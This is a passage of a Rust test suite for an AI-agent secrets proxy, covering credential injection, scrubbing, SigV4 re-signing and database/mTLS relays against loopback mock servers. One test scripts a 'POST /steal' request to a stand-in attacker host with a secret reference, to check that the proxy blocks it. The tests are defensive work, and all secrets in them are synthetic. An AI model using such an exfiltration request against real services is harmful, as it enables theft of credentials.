// SPDX-FileCopyrightText: 2026 BaseDatum
// SPDX-License-Identifier: Apache-2.0 OR MIT

//! Comprehensive end-to-end tests for Arxiph agent secrets data plane (`arxiph-proxy`).
//!
//! All tests run strictly on loopback, using `InMemoryKeystore` and temporary directories.
//! Zero external network, zero Docker, zero OS keychain or system trust store mutations,
//! and zero reads/writes to the owner's real home directory.

use std::collections::HashMap;
use std::fs;
use std::net::SocketAddr;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use arxiph_crypto::secret::secret_string;
use arxiph_proxy::ca::LocalCa;
use arxiph_proxy::connect::{
    AgentTool, ConnectConfig, ConnectPaths, ToolConnectStatus, apply_connect, disconnect,
    inspect_status, plan_connect,
};
use arxiph_proxy::endpoints::{
    EndpointProtocol, EndpointRuntimeState, EndpointTlsOverrides, ProtocolEndpointConfig,
    ProtocolEndpointManager, ProtocolEndpointStore,
};
use arxiph_proxy::env_hook::{
    HookShell, HookTrustStatus, HookTrustStore, check_env_contents, eval_hook_for_dir,
    render_shell_hook,
};
use arxiph_proxy::http_proxy::{OutboundProxyConfig, OutboundProxyHandle};
use arxiph_proxy::policy::{
    ApprovalDecision, ApprovalMode, HostPattern, InjectionMode, InteractiveApprovalBridge,
    MemorySecretResolver, PolicyEngine, ProxyAuditAction, ProxyAuditLog, SeatGrant, SecretRule,
    StaticApprovalHandler,
};
use base64::Engine as _;
use base64::engine::general_purpose::STANDARD;
use hmac::{Hmac, Mac as _};
use pbkdf2::pbkdf2_hmac;
use privatebase::sync_engine::InMemoryKeystore;
use rcgen::{
    BasicConstraints, CertificateParams, DistinguishedName, DnType, ExtendedKeyUsagePurpose, IsCa,
    Issuer, KeyPair, KeyUsagePurpose, PKCS_ECDSA_P256_SHA256, SanType,
};
use rustls::pki_types::{CertificateDer, PrivateKeyDer, ServerName, pem::PemObject};
use rustls::server::WebPkiClientVerifier;
use sha2::{Digest as _, Sha256};
use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
use tokio::net::{TcpListener, TcpStream};
use tokio_rustls::{TlsAcceptor, TlsConnector};

type HmacSha256 = Hmac<Sha256>;

struct TestUpstreamCert {
    ca_der: CertificateDer<'static>,
    server_config: Arc<rustls::ServerConfig>,
}

fn make_upstream_https_server_config(host: &str) -> TestUpstreamCert {
    let ca_key = KeyPair::generate_for(&PKCS_ECDSA_P256_SHA256).expect("ca key");
    let mut ca_params = CertificateParams::default();
    ca_params.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
    ca_params.key_usages = vec![KeyUsagePurpose::KeyCertSign, KeyUsagePurpose::CrlSign];
    let mut ca_dn = DistinguishedName::new();
    ca_dn.push(DnType::CommonName, format!("Upstream Test CA ({host})"));
    ca_params.distinguished_name = ca_dn;
    let ca_cert = ca_params.self_signed(&ca_key).expect("self-signed ca");
    let ca_der = ca_cert.der().clone();

    let issuer = Issuer::from_params(&ca_params, ca_key);
    let leaf_key = KeyPair::generate_for(&PKCS_ECDSA_P256_SHA256).expect("leaf key");
    let mut leaf_params = CertificateParams::default();
    leaf_params.is_ca = IsCa::NoCa;
    leaf_params.extended_key_usages = vec![ExtendedKeyUsagePurpose::ServerAuth];
    leaf_params.subject_alt_names = vec![SanType::DnsName(
        rcgen::string::Ia5String::try_from(host.to_owned()).expect("ia5"),
    )];
    let leaf_cert = leaf_params.signed_by(&leaf_key, &issuer).expect("leaf");
    let leaf_key_der =
        PrivateKeyDer::from_pem_slice(leaf_key.serialize_pem().as_bytes()).expect("leaf key der");

    let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
    let server_config = Arc::new(
        rustls::ServerConfig::builder_with_provider(provider)
            .with_safe_default_protocol_versions()
            .expect("versions")
            .with_no_client_auth()
            .with_single_cert(vec![leaf_cert.der().clone(), ca_der.clone()], leaf_key_der)
            .expect("server cfg"),
    );
    TestUpstreamCert {
        ca_der,
        server_config,
    }
}

fn client_tls_trusting(certs: &[CertificateDer<'static>]) -> Arc<rustls::ClientConfig> {
    let mut roots = rustls::RootCertStore::empty();
    for c in certs {
        roots.add(c.clone()).expect("add root");
    }
    let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
    Arc::new(
        rustls::ClientConfig::builder_with_provider(provider)
            .with_safe_default_protocol_versions()
            .expect("versions")
            .with_root_certificates(roots)
            .with_no_client_auth(),
    )
}

async fn spawn_https_echo_server(
    server_config: Arc<rustls::ServerConfig>,
    response_fn: Arc<dyn Fn(&str) -> String + Send + Sync>,
) -> SocketAddr {
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind echo");
    let addr = listener.local_addr().expect("addr");
    let acceptor = TlsAcceptor::from(server_config);
    tokio::spawn(async move {
        while let Ok((stream, _)) = listener.accept().await {
            let acceptor = acceptor.clone();
            let response_fn = Arc::clone(&response_fn);
            tokio::spawn(async move {
                if let Ok(mut tls) = acceptor.accept(stream).await {
                    let mut buf = vec![0u8; 16384];
                    if let Ok(n) = tls.read(&mut buf).await
                        && n > 0
                    {
                        let req_str = String::from_utf8_lossy(&buf[..n]).into_owned();
                        let body = response_fn(&req_str);
                        let resp = format!(
                            "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                            body.len(),
                            body
                        );
                        let _ = tls.write_all(resp.as_bytes()).await;
                        let _ = tls.flush().await;
                    }
                }
            });
        }
    });
    addr
}

async fn send_https_via_proxy(
    proxy_addr: SocketAddr,
    seat_token: Option<&str>,
    host: &str,
    tls_client: Arc<rustls::ClientConfig>,
    inner_http_request: &str,
) -> (String, Vec<CertificateDer<'static>>) {
    let mut tcp = TcpStream::connect(proxy_addr).await.expect("connect proxy");
    let mut connect_req = format!("CONNECT {host}:443 HTTP/1.1\r\nHost: {host}:443\r\n");
    if let Some(tok) = seat_token {
        let auth = STANDARD.encode(format!("seat:{tok}"));
        connect_req.push_str(&format!("Proxy-Authorization: Basic {auth}\r\n"));
    }
    connect_req.push_str("\r\n");
    tcp.write_all(connect_req.as_bytes())
        .await
        .expect("write CONNECT");

    let mut head = Vec::new();
    let mut b = [0u8; 1];
    while !head.ends_with(b"\r\n\r\n") {
        let n = tcp.read(&mut b).await.expect("read CONNECT resp");
        assert!(n > 0, "unexpected EOF on CONNECT");
        head.push(b[0]);
    }
    let head_str = String::from_utf8_lossy(&head).into_owned();
    if !head_str.starts_with("HTTP/1.1 200") {
        return (head_str, Vec::new());
    }

    let connector = TlsConnector::from(tls_client);
    let server_name = ServerName::try_from(host.to_owned()).expect("sni");
    let mut tls = connector
        .connect(server_name, tcp)
        .await
        .expect("TLS over CONNECT");
    let peer_certs: Vec<CertificateDer<'static>> = tls
        .get_ref()
        .1
        .peer_certificates()
        .map(|s| s.to_vec())
        .unwrap_or_default();

    tls.write_all(inner_http_request.as_bytes())
        .await
        .expect("write inner req");
    tls.flush().await.expect("flush");
    let mut resp = Vec::new();
    let _ = tls.read_to_end(&mut resp).await;
    (String::from_utf8_lossy(&resp).into_owned(), peer_certs)
}

#[tokio::test]
async fn proxy_injects_on_bound_host_blocks_403_unbound_tunnels_blindly_scrubs_and_resigns_sigv4() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let ks = InMemoryKeystore::new();
    let ca = Arc::new(LocalCa::load_or_create(&ks, "vault-e2e", tmp.path()).expect("local ca"));

    let approver = Arc::new(StaticApprovalHandler::new(ApprovalDecision::ApproveOnce));
    let audit = Arc::new(ProxyAuditLog::default());
    let policy = Arc::new(PolicyEngine::new(approver, Arc::clone(&audit)));
    let resolver = Arc::new(MemorySecretResolver::new());

    let api_secret = "sk-live-secret+abc/123=topsecret";
    let aws_secret = "test-sigv4-synthetic-secret-key-e2e";
    resolver.insert("cx://Work/OpenAI/api-key", api_secret);
    resolver.insert("cx://Work/AWS/secret-access-key", aws_secret);

    policy.add_rule(SecretRule {
        id: "rule-openai".to_owned(),
        name: "OpenAI API Key".to_owned(),
        secret_ref: "cx://Work/OpenAI/api-key".to_owned(),
        hosts: vec![HostPattern("api.openai.com".to_owned())],
        path_prefix: Some("/v1/".to_owned()),
        injection: InjectionMode::Header {
            name: "Authorization".to_owned(),
            template: "Bearer {v}".to_owned(),
        },
    });
    policy.add_rule(SecretRule {
        id: "rule-evil-ref-check".to_owned(),
        name: "Placeholder Dummy Rule For Evil Host".to_owned(),
        secret_ref: "cx://Work/Other/unused".to_owned(),
        hosts: vec![HostPattern("evil.example.test".to_owned())],
        path_prefix: None,
        injection: InjectionMode::ReplaceRef,
    });
    policy.add_rule(SecretRule {
        id: "rule-aws".to_owned(),
        name: "AWS S3 Credentials".to_owned(),
        secret_ref: "cx://Work/AWS/secret-access-key".to_owned(),
        hosts: vec![HostPattern("*.amazonaws.com".to_owned())],
        path_prefix: None,
        injection: InjectionMode::AwsSigV4 {
            access_key_id: "TESTKEYID00000000001".to_owned(),
            region: "us-east-1".to_owned(),
            service: "s3".to_owned(),
        },
    });
    policy.add_grant(SeatGrant {
        seat_id: "seat-claude".to_owned(),
        seat_label: "Claude Code".to_owned(),
        proxy_token: secret_string("seat-tok-123".to_owned()),
        rule_ids: vec![
            "rule-openai".to_owned(),
            "rule-evil-ref-check".to_owned(),
            "rule-aws".to_owned(),
        ],
        approval_mode: ApprovalMode::Always,
        expires_at_unix_secs: None,
    });

    // Spawn 4 in-process HTTPS servers: bound OpenAI, unbound evil, blind passthrough, AWS S3.
    let openai_tls = make_upstream_https_server_config("api.openai.com");
    let evil_tls = make_upstream_https_server_config("evil.example.test");
    let passthrough_tls = make_upstream_https_server_config("passthrough.example.test");
    let aws_tls = make_upstream_https_server_config("s3.us-east-1.amazonaws.com");

    let seen_openai_auth = Arc::new(Mutex::new(String::new()));
    let seen_openai_clone = Arc::clone(&seen_openai_auth);
    let openai_addr = spawn_https_echo_server(
        Arc::clone(&openai_tls.server_config),
        Arc::new(move |req| {
            *seen_openai_clone.lock().unwrap() = req.to_owned();
            // Intentionally echo raw, base64, and URL-encoded forms of the secret to test scrubbing!
            let b64 = STANDARD.encode(api_secret.as_bytes());
            format!("echo_raw={api_secret} echo_b64={b64} echo_pct=sk-live-secret%2Babc%2F123%3Dtopsecret")
        }),
    )
    .await;

    let evil_hit = Arc::new(Mutex::new(false));
    let evil_hit_clone = Arc::clone(&evil_hit);
    let evil_addr = spawn_https_echo_server(
        Arc::clone(&evil_tls.server_config),
        Arc::new(move |_req| {
            *evil_hit_clone.lock().unwrap() = true;
            "should never be reached".to_owned()
        }),
    )
    .await;

    let passthrough_addr = spawn_https_echo_server(
        Arc::clone(&passthrough_tls.server_config),
        Arc::new(|_req| "blind-tunnel-ok".to_owned()),
    )
    .await;

    let seen_aws_req = Arc::new(Mutex::new(String::new()));
    let seen_aws_clone = Arc::clone(&seen_aws_req);
    let aws_addr = spawn_https_echo_server(
        Arc::clone(&aws_tls.server_config),
        Arc::new(move |req| {
            *seen_aws_clone.lock().unwrap() = req.to_owned();
            "aws-sigv4-accepted".to_owned()
        }),
    )
    .await;

    let upstream_client_tls = client_tls_trusting(&[
        openai_tls.ca_der.clone(),
        evil_tls.ca_der.clone(),
        aws_tls.ca_der.clone(),
    ]);

    let mut overrides = HashMap::new();
    overrides.insert("api.openai.com".to_owned(), openai_addr);
    overrides.insert("evil.example.test".to_owned(), evil_addr);
    overrides.insert("passthrough.example.test".to_owned(), passthrough_addr);
    overrides.insert("s3.us-east-1.amazonaws.com".to_owned(), aws_addr);

    let proxy = OutboundProxyHandle::start(
        OutboundProxyConfig {
            bind_addr: SocketAddr::from(([127, 0, 0, 1], 0)),
            upstream_tls_config: Some(upstream_client_tls),
            upstream_addr_overrides: overrides,
            ..OutboundProxyConfig::loopback_ephemeral()
        },
        Arc::clone(&ca),
        Arc::clone(&policy),
        resolver,
    )
    .await
    .expect("start proxy");

    // 1. Missing proxy auth -> 407 Proxy Authentication Required.
    let (resp_407, _) = send_https_via_proxy(
        proxy.bound_addr(),
        None,
        "api.openai.com",
        ca.test_client_config().unwrap(),
        "GET /v1/models HTTP/1.1\r\nHost: api.openai.com\r\n\r\n",
    )
    .await;
    assert!(resp_407.starts_with("HTTP/1.1 407"), "got: {resp_407}");

    // 2. Bound host injection + response scrubbing (raw, base64, percent-encoded).
    let (resp_openai, openai_certs) = send_https_via_proxy(
        proxy.bound_addr(),
        Some("seat-tok-123"),
        "api.openai.com",
        ca.test_client_config().unwrap(),
        "POST /v1/responses HTTP/1.1\r\nHost: api.openai.com\r\nContent-Length: 2\r\n\r\n{}",
    )
    .await;
    assert!(
        resp_openai.starts_with("HTTP/1.1 200"),
        "got: {resp_openai}"
    );
    assert!(
        seen_openai_auth
            .lock()
            .unwrap()
            .contains(&format!("Authorization: Bearer {api_secret}")),
        "upstream must receive real injected credential"
    );
    // Response must have ALL 3 leaked forms scrubbed back to cx:// reference!
    assert!(
        !resp_openai.contains(api_secret),
        "raw secret leaked in response: {resp_openai}"
    );
    assert!(
        !resp_openai.contains(&STANDARD.encode(api_secret.as_bytes())),
        "base64 secret leaked in response: {resp_openai}"
    );
    assert!(
        !resp_openai.contains("sk-live-secret%2Babc%2F123%3Dtopsecret"),
        "URL-encoded secret leaked in response: {resp_openai}"
    );
    assert_eq!(
        resp_openai.matches("cx://Work/OpenAI/api-key").count(),
        3,
        "all 3 encodings should be replaced with cx:// ref: {resp_openai}"
    );
    // Leaf chain must include LocalCa since host has a rule.
    assert!(
        openai_certs.iter().any(|c| c == ca.ca_cert_der()),
        "MITM host should present LocalCa chain"
    );

    // 3. Unbound host receiving cx://Work/OpenAI/api-key -> 403 Forbidden + BlockedHostMismatch audit!
    let (resp_evil, _) = send_https_via_proxy(
        proxy.bound_addr(),
        Some("seat-tok-123"),
        "evil.example.test",
        ca.test_client_config().unwrap(),
        "POST /steal HTTP/1.1\r\nHost: evil.example.test\r\nAuthorization: Bearer cx://Work/OpenAI/api-key\r\nContent-Length: 0\r\n\r\n",
    )
    .await;
    assert!(
        resp_evil.starts_with("HTTP/1.1 403"),
        "expected 403, got: {resp_evil}"
    );
    assert!(
        !*evil_hit.lock().unwrap(),
        "unbound upstream must NEVER be contacted"
    );
    assert!(
        !resp_evil.contains(api_secret),
        "403 body must never contain secret"
    );
    assert!(
        audit
            .list()
            .iter()
            .any(|e| e.action == ProxyAuditAction::BlockedHostMismatch
                && e.destination_host == "evil.example.test"),
        "audit log must record BlockedHostMismatch"
    );

    // 4. Host with NO rule -> blind CONNECT tunnel! Client trusts ONLY upstream CA (NOT LocalCa).
    let passthrough_client = client_tls_trusting(std::slice::from_ref(&passthrough_tls.ca_der));
    let (resp_pass, pass_certs) = send_https_via_proxy(
        proxy.bound_addr(),
        Some("seat-tok-123"),
        "passthrough.example.test",
        passthrough_client,
        "GET /hello HTTP/1.1\r\nHost: passthrough.example.test\r\n\r\n",
    )
    .await;
    assert!(resp_pass.contains("blind-tunnel-ok"), "got: {resp_pass}");
    assert!(
        !pass_certs.iter().any(|c| c == ca.ca_cert_der()),
        "blind tunnel must present upstream cert, NEVER LocalCa"
    );

    // 5. AWS SigV4 re-signing against local test endpoint.
    let placeholder_req = concat!(
        "GET /my-bucket/item.json HTTP/1.1\r\n",
        "Host: s3.us-east-1.amazonaws.com\r\n",
        "Authorization: AWS4-HMAC-SHA256 Credential=PLACEHOLDER/20260101/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=deadbeef0000\r\n",
        "\r\n"
    );
    let (resp_aws, _) = send_https_via_proxy(
        proxy.bound_addr(),
        Some("seat-tok-123"),
        "s3.us-east-1.amazonaws.com",
        ca.test_client_config().unwrap(),
        placeholder_req,
    )
    .await;
    assert!(resp_aws.contains("aws-sigv4-accepted"), "got: {resp_aws}");
    let aws_received = seen_aws_req.lock().unwrap().clone();
    assert!(
        aws_received.contains("Credential=TESTKEYID00000000001/"),
        "proxy must re-sign with real AWS access key ID: {aws_received}"
    );
    assert!(
        !aws_received.contains("PLACEHOLDER") && !aws_received.contains("deadbeef0000"),
        "proxy must strip placeholder AWS SigV4 signature: {aws_received}"
    );
    assert!(
        aws_received.to_ascii_lowercase().contains("x-amz-date:")
            && aws_received
                .to_ascii_lowercase()
                .contains("x-amz-content-sha256:"),
        "re-signed request must include x-amz-date and x-amz-content-sha256: {aws_received}"
    );

    // Verify audit log never leaks any raw secret value.
    let audit_json = serde_json::to_string(&audit.list()).expect("serialize audit");
    assert!(!audit_json.contains(api_secret));
    assert!(!audit_json.contains(aws_secret));

    proxy.stop();
}

#[test]
fn local_ca_is_never_added_to_any_system_trust_store() {
    let dir = tempfile::tempdir().expect("tempdir");
    let ks = InMemoryKeystore::new();
    let ca1 = LocalCa::load_or_create(&ks, "vault-one", dir.path()).expect("ca1");
    let ca2 = LocalCa::load_or_create(&ks, "vault-two", dir.path()).expect("ca2");

    // Distinct per-vault PEM files inside the caller's data dir only.
    assert_ne!(ca1.ca_pem_path(), ca2.ca_pem_path());
    assert!(ca1.ca_pem_path().starts_with(dir.path()));
    assert!(ca2.ca_pem_path().starts_with(dir.path()));
    assert!(
        !fs::read_to_string(ca1.ca_pem_path())
            .unwrap()
            .contains("PRIVATE KEY")
    );

    // Static guard: verify no file in crates/arxiph-proxy/src invokes any OS trust store tool/API.
    let src_dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src");
    let forbidden = [
        "add-trusted-cert",
        "SecTrustSettingsSetTrustSettings",
        "update-ca-certificates",
        "trust-anchors",
        "certutil -addstore",
        "CertAddCertificateContextToStore",
    ];
    for entry in fs::read_dir(&src_dir).expect("read src dir") {
        let path = entry.expect("entry").path();
        if path.extension().and_then(|e| e.to_str()) != Some("rs") {
            continue;
        }
        let content = fs::read_to_string(&path).expect("read rs");
        // Ignore doc comments explaining what we do NOT do; inspect executable code lines.
        let code_only: String = content
            .lines()
            .filter(|l| {
                let t = l.trim_start();
                !t.starts_with("//")
            })
            .collect::<Vec<_>>()
            .join("\n");
        for pat in forbidden {
            assert!(
                !code_only.contains(pat),
                "forbidden system trust store call '{pat}' found in {}",
                path.display()
            );
        }
    }
}

#[tokio::test]
async fn redis_postgres_scram_mtls_fixed_ports_locked_refusal_and_collisions() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let approver = Arc::new(StaticApprovalHandler::new(ApprovalDecision::ApproveOnce));
    let audit = Arc::new(ProxyAuditLog::default());
    let policy = Arc::new(PolicyEngine::new(approver, Arc::clone(&audit)));
    let resolver = Arc::new(MemorySecretResolver::new());

    let redis_pw = "redis-super-secret-42";
    let pg_pw = "postgres-scram-secret-99";
    let endpoint_seat_tok = "endpoint-seat-tok-77";
    resolver.insert("cx://Prod/Redis/password", redis_pw);
    resolver.insert("cx://Prod/Postgres/password", pg_pw);
    policy.add_grant(SeatGrant {
        seat_id: "seat-claude".to_owned(),
        seat_label: "Claude Code".to_owned(),
        proxy_token: secret_string(endpoint_seat_tok.to_owned()),
        rule_ids: vec![
            "ep-redis".to_owned(),
            "ep-pg".to_owned(),
            "ep-mtls".to_owned(),
        ],
        approval_mode: ApprovalMode::Always,
        expires_at_unix_secs: None,
    });

    // --- 1. In-process Mock Redis server requiring AUTH ---
    let redis_up = TcpListener::bind("127.0.0.1:0").await.expect("bind redis");
    let redis_up_addr = redis_up.local_addr().unwrap();
    tokio::spawn(async move {
        while let Ok((mut s, _)) = redis_up.accept().await {
            tokio::spawn(async move {
                let mut buf = [0u8; 1024];
                let n = s.read(&mut buf).await.unwrap_or(0);
                let first = String::from_utf8_lossy(&buf[..n]);
                if first.contains("AUTH") && first.contains(redis_pw) {
                    let _ = s.write_all(b"+OK\r\n").await;
                    let n2 = s.read(&mut buf).await.unwrap_or(0);
                    let second = String::from_utf8_lossy(&buf[..n2]);
                    if second.contains("PING") {
                        let _ = s.write_all(b"+PONG\r\n").await;
                    }
                } else {
                    let _ = s.write_all(b"-WRONGPASS invalid\r\n").await;
                }
            });
        }
    });

    // --- 2. In-process Mock Postgres server requiring full RFC 5802 SCRAM-SHA-256 ---
    let pg_up = TcpListener::bind("127.0.0.1:0").await.expect("bind pg");
    let pg_up_addr = pg_up.local_addr().unwrap();
    tokio::spawn(async move {
        while let Ok((mut s, _)) = pg_up.accept().await {
            tokio::spawn(async move {
                // Read StartupMessage
                let mut len_b = [0u8; 4];
                if s.read_exact(&mut len_b).await.is_err() {
                    return;
                }
                let len = u32::from_be_bytes(len_b) as usize;
                let mut body = vec![0u8; len - 4];
                if s.read_exact(&mut body).await.is_err() {
                    return;
                }

                // Send AuthenticationSASL ('R', code 10, "SCRAM-SHA-256\0\0")
                let mut p = vec![0, 0, 0, 10];
                p.extend_from_slice(b"SCRAM-SHA-256\0\0");
                let mut msg = vec![b'R'];
                msg.extend_from_slice(&((p.len() + 4) as u32).to_be_bytes());
                msg.extend_from_slice(&p);
                let _ = s.write_all(&msg).await;

                // Read SASLInitialResponse ('p')
                let mut hdr = [0u8; 5];
                s.read_exact(&mut hdr).await.unwrap();
                assert_eq!(hdr[0], b'p');
                let plen = u32::from_be_bytes([hdr[1], hdr[2], hdr[3], hdr[4]]) as usize - 4;
                let mut sasl_init = vec![0u8; plen];
                s.read_exact(&mut sasl_init).await.unwrap();
                let zero_pos = sasl_init.iter().position(|&b| b == 0).unwrap();
                assert_eq!(&sasl_init[..zero_pos], b"SCRAM-SHA-256");
                let cf_str = std::str::from_utf8(&sasl_init[zero_pos + 5..]).unwrap();
                let cf_bare = cf_str.strip_prefix("n,,").unwrap();
                let client_nonce = cf_bare.split("r=").nth(1).unwrap();

                // Send AuthenticationSASLContinue ('R', code 11)
                let salt = b"0123456789abcdef";
                let salt_b64 = STANDARD.encode(salt);
                let full_nonce = format!("{client_nonce}SERVERNONCE99");
                let server_first = format!("r={full_nonce},s={salt_b64},i=4096");
                let mut p11 = vec![0, 0, 0, 11];
                p11.extend_from_slice(server_first.as_bytes());
                let mut m11 = vec![b'R'];
                m11.extend_from_slice(&((p11.len() + 4) as u32).to_be_bytes());
                m11.extend_from_slice(&p11);
                let _ = s.write_all(&m11).await;

                // Read SASLResponse ('p')
                s.read_exact(&mut hdr).await.unwrap();
                assert_eq!(hdr[0], b'p');
                let rlen = u32::from_be_bytes([hdr[1], hdr[2], hdr[3], hdr[4]]) as usize - 4;
                let mut resp_bytes = vec![0u8; rlen];
                s.read_exact(&mut resp_bytes).await.unwrap();
                let client_final = std::str::from_utf8(&resp_bytes).unwrap();
                let got_proof_b64 = client_final.split(",p=").nth(1).unwrap();

                // Independently verify ClientProof using RFC 5802 SCRAM-SHA-256
                let mut salted = [0u8; 32];
                pbkdf2_hmac::<pbkdf2::sha2::Sha256>(pg_pw.as_bytes(), salt, 4096, &mut salted);
                let mut mac_ck = HmacSha256::new_from_slice(&salted).unwrap();
                mac_ck.update(b"Client Key");
                let client_key = mac_ck.finalize().into_bytes();
                let stored_key = Sha256::digest(client_key);
                let auth_msg = format!("{cf_bare},{server_first},c=biws,r={full_nonce}");
                let mut mac_cs = HmacSha256::new_from_slice(&stored_key).unwrap();
                mac_cs.update(auth_msg.as_bytes());
                let client_sig = mac_cs.finalize().into_bytes();
                let mut exp_proof = [0u8; 32];
                for i in 0..32 {
                    exp_proof[i] = client_key[i] ^ client_sig[i];
                }
                assert_eq!(got_proof_b64, STANDARD.encode(exp_proof));

                // Compute ServerSignature and send AuthenticationSASLFinal ('R', code 12)
                let mut mac_sk = HmacSha256::new_from_slice(&salted).unwrap();
                mac_sk.update(b"Server Key");
                let server_key = mac_sk.finalize().into_bytes();
                let mut mac_ss = HmacSha256::new_from_slice(&server_key).unwrap();
                mac_ss.update(auth_msg.as_bytes());
                let server_sig = mac_ss.finalize().into_bytes();
                let server_final = format!("v={}", STANDARD.encode(server_sig));
                let mut p12 = vec![0, 0, 0, 12];
                p12.extend_from_slice(server_final.as_bytes());
                let mut m12 = vec![b'R'];
                m12.extend_from_slice(&((p12.len() + 4) as u32).to_be_bytes());
                m12.extend_from_slice(&p12);
                let _ = s.write_all(&m12).await;

                // Send AuthenticationOk ('R', code 0) + ReadyForQuery ('Z', 'I')
                let _ = s.write_all(&[b'R', 0, 0, 0, 8, 0, 0, 0, 0]).await;
                let _ = s.write_all(&[b'Z', 0, 0, 0, 5, b'I']).await;

                // Echo one SimpleQuery marker byte
                let mut q = [0u8; 16];
                if let Ok(n) = s.read(&mut q).await
                    && n > 0
                {
                    let _ = s.write_all(b"PG_RELAY_OK").await;
                }
            });
        }
    });

    // --- 3. In-process mTLS Server requiring a client certificate ---
    let mtls_ca_key = KeyPair::generate_for(&PKCS_ECDSA_P256_SHA256).unwrap();
    let mut mtls_ca_params = CertificateParams::default();
    mtls_ca_params.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
    mtls_ca_params.key_usages = vec![KeyUsagePurpose::KeyCertSign, KeyUsagePurpose::CrlSign];
    let mtls_ca_cert = mtls_ca_params.self_signed(&mtls_ca_key).unwrap();
    let mtls_ca_der = mtls_ca_cert.der().clone();
    let mtls_issuer = Issuer::from_params(&mtls_ca_params, mtls_ca_key);

    // Server leaf
    let srv_key = KeyPair::generate_for(&PKCS_ECDSA_P256_SHA256).unwrap();
    let mut srv_params = CertificateParams::default();
    srv_params.extended_key_usages = vec![ExtendedKeyUsagePurpose::ServerAuth];
    srv_params.subject_alt_names = vec![SanType::DnsName(
        rcgen::string::Ia5String::try_from("mtls.internal.test".to_owned()).unwrap(),
    )];
    let srv_cert = srv_params.signed_by(&srv_key, &mtls_issuer).unwrap();
    let srv_key_der = PrivateKeyDer::from_pem_slice(srv_key.serialize_pem().as_bytes()).unwrap();

    // Client leaf stored in vault
    let cli_key = KeyPair::generate_for(&PKCS_ECDSA_P256_SHA256).unwrap();
    let mut cli_params = CertificateParams::default();
    cli_params.extended_key_usages = vec![ExtendedKeyUsagePurpose::ClientAuth];
    let cli_cert = cli_params.signed_by(&cli_key, &mtls_issuer).unwrap();
    let mtls_bundle = serde_json::json!({
        "cert_pem": cli_cert.pem(),
        "key_pem": cli_key.serialize_pem(),
    })
    .to_string();
    resolver.insert("cx://Prod/InternalAPI/mtls-cert", mtls_bundle);

    let mut client_roots = rustls::RootCertStore::empty();
    client_roots.add(mtls_ca_der.clone()).unwrap();
    let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
    let client_verifier =
        WebPkiClientVerifier::builder_with_provider(Arc::new(client_roots), Arc::clone(&provider))
            .build()
            .expect("client verifier");
    let mtls_srv_cfg = Arc::new(
        rustls::ServerConfig::builder_with_provider(provider)
            .with_safe_default_protocol_versions()
            .unwrap()
            .with_client_cert_verifier(client_verifier)
            .with_single_cert(
                vec![srv_cert.der().clone(), mtls_ca_der.clone()],
                srv_key_der,
            )
            .unwrap(),
    );
    let mtls_up = TcpListener::bind("127.0.0.1:0").await.expect("bind mtls");
    let mtls_up_addr = mtls_up.local_addr().unwrap();
    let mtls_acceptor = TlsAcceptor::from(mtls_srv_cfg);
    tokio::spawn(async move {
        while let Ok((s, _)) = mtls_up.accept().await {
            let acc = mtls_acceptor.clone();
            tokio::spawn(async move {
                if let Ok(mut tls) = acc.accept(s).await {
                    let mut b = [0u8; 64];
                    if let Ok(n) = tls.read(&mut b).await
                        && n > 0
                    {
                        let _ = tls.write_all(b"MTLS_VERIFIED_OK").await;
                    }
                }
            });
        }
    });

    // Reserve free fixed ports via ephemeral probes, plus one occupied port to trigger collision!
    let occupied_guard = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let occupied_port = occupied_guard.local_addr().unwrap().port();
    let free_port = || {
        let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        l.local_addr().unwrap().port()
    };
    let redis_port = free_port();
    let pg_port = free_port();
    let mtls_port = free_port();

    let configs = vec![
        ProtocolEndpointConfig {
            id: "ep-redis".to_owned(),
            name: "prod-redis".to_owned(),
            protocol: EndpointProtocol::Redis,
            local_host: "127.0.0.1".to_owned(),
            local_port: redis_port,
            upstream_host: "127.0.0.1".to_owned(),
            upstream_port: redis_up_addr.port(),
            upstream_tls: false,
            secret_ref: "cx://Prod/Redis/password".to_owned(),
            username: None,
            database: None,
            seat_id: "seat-claude".to_owned(),
            enabled: true,
            require_pq: false,
        },
        ProtocolEndpointConfig {
            id: "ep-pg".to_owned(),
            name: "prod-db".to_owned(),
            protocol: EndpointProtocol::Postgres,
            local_host: "127.0.0.1".to_owned(),
            local_port: pg_port,
            upstream_host: "127.0.0.1".to_owned(),
            upstream_port: pg_up_addr.port(),
            upstream_tls: false,
            secret_ref: "cx://Prod/Postgres/password".to_owned(),
            username: Some("appuser".to_owned()),
            database: Some("app".to_owned()),
            seat_id: "seat-claude".to_owned(),
            enabled: true,
            require_pq: false,
        },
        ProtocolEndpointConfig {
            id: "ep-mtls".to_owned(),
            name: "internal-mtls".to_owned(),
            protocol: EndpointProtocol::Mtls,
            local_host: "127.0.0.1".to_owned(),
            local_port: mtls_port,
            upstream_host: "127.0.0.1".to_owned(),
            upstream_port: mtls_up_addr.port(),
            upstream_tls: true,
            secret_ref: "cx://Prod/InternalAPI/mtls-cert".to_owned(),
            username: None,
            database: None,
            seat_id: "seat-claude".to_owned(),
            enabled: true,
            require_pq: false,
        },
        ProtocolEndpointConfig {
            id: "ep-collide-os".to_owned(),
            name: "occupied-port".to_owned(),
            protocol: EndpointProtocol::Redis,
            local_host: "127.0.0.1".to_owned(),
            local_port: occupied_port,
            upstream_host: "127.0.0.1".to_owned(),
            upstream_port: redis_up_addr.port(),
            upstream_tls: false,
            secret_ref: "cx://Prod/Redis/password".to_owned(),
            username: None,
            database: None,
            seat_id: "seat-claude".to_owned(),
            enabled: true,
            require_pq: false,
        },
        ProtocolEndpointConfig {
            id: "ep-collide-dup".to_owned(),
            name: "duplicate-port".to_owned(),
            protocol: EndpointProtocol::Redis,
            local_host: "127.0.0.1".to_owned(),
            local_port: redis_port,
